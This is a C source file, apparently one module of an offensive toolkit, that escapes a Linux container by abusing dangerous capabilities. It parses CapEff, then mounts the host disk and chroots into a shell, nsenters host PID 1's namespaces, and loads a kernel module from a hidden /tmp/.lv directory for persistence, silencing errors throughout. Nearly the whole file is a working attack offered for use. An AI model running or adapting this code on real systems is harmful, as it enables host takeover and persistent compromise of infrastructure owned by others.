/*
 * CONTAINER ESCAPE: CAP_ADD exploit
 * Checks for dangerous capabilities in the container
 * and abuses CAP_SYS_ADMIN/CAP_SYS_PTRACE to escape.
 */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
#include <sys/capability.h>

void plat_cap_add(void) {
#ifdef PAL_OS_LINUX
    /* Read /proc/self/status for CapEff */
    char buf[256];
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd < 0) return;
    int n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return;
    buf[n] = 0;

    char *p = strstr(buf, "CapEff:");
    if (!p) return;
    p += 7;
    u64 cap = strtoull(p, NULL, 16);

    /* Check for dangerous capabilities */
    int has_sys_admin = cap & (1ULL << 21);  /* CAP_SYS_ADMIN */
    int has_sys_ptrace = cap & (1ULL << 19); /* CAP_SYS_PTRACE */
    int has_sys_module = cap & (1ULL << 16); /* CAP_SYS_MODULE */
    int has_dac_override = cap & (1ULL << 1); /* CAP_DAC_OVERRIDE */

    if (has_sys_admin) {
        /* Mount host filesystem */
        system("mount /dev/sda1 /mnt/host 2>/dev/null");
        system("mount -t proc proc /mnt/host/proc 2>/dev/null");
        /* Chroot into host */
        system("chroot /mnt/host /bin/bash 2>/dev/null");
    }
    if (has_sys_ptrace) {
        /* ptrace host PID 1 */
        system("nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash 2>/dev/null");
    }
    if (has_sys_module) {
        /* Load kernel module for persistence */
        system("insmod /tmp/.lv/kmod.ko 2>/dev/null");
    }
#endif
    g_state.mod_count++;
}
